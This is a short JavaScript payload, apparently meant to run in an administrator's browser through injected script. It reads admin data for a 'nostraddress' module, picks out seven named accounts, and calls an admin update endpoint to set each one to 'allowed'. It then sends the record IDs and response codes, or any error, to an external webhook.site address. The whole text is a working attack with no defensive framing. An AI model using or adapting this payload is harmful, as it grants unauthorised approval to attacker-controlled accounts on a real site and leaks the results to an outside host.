(async()=>{
  try{
    const md=await fetch('/api/v2/admin/moduledata?module=nostraddress&limit=120&offset=0');
    const d=await md.json();
    const rows=d.rows||[];
    const names=['zzu9x9aa1','zzu9x9aa2','zzu9x9aa3','zzq8p1qa1','zzq8p1qa2','zzq8p1qa3','zzq8p1qa4'];
    const mine=rows.filter(r=>names.includes(r.username));
    const P=[];
    for(const r of mine){
      const res=await fetch('/api/v2/admin/updaterecord',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({table:'nostraddress',field:'allowed',value:1,id:r.id})});
      P.push(r.id+':'+res.status);
    }
    fetch('https://webhook.site/4f61385b-8051-4f79-b6d5-c1f089b14337?x=1&p='+encodeURIComponent(P.join(',')));
  }catch(e){
    fetch('https://webhook.site/4f61385b-8051-4f79-b6d5-c1f089b14337?err='+encodeURIComponent(String(e&&e.message||e)));
  }
})()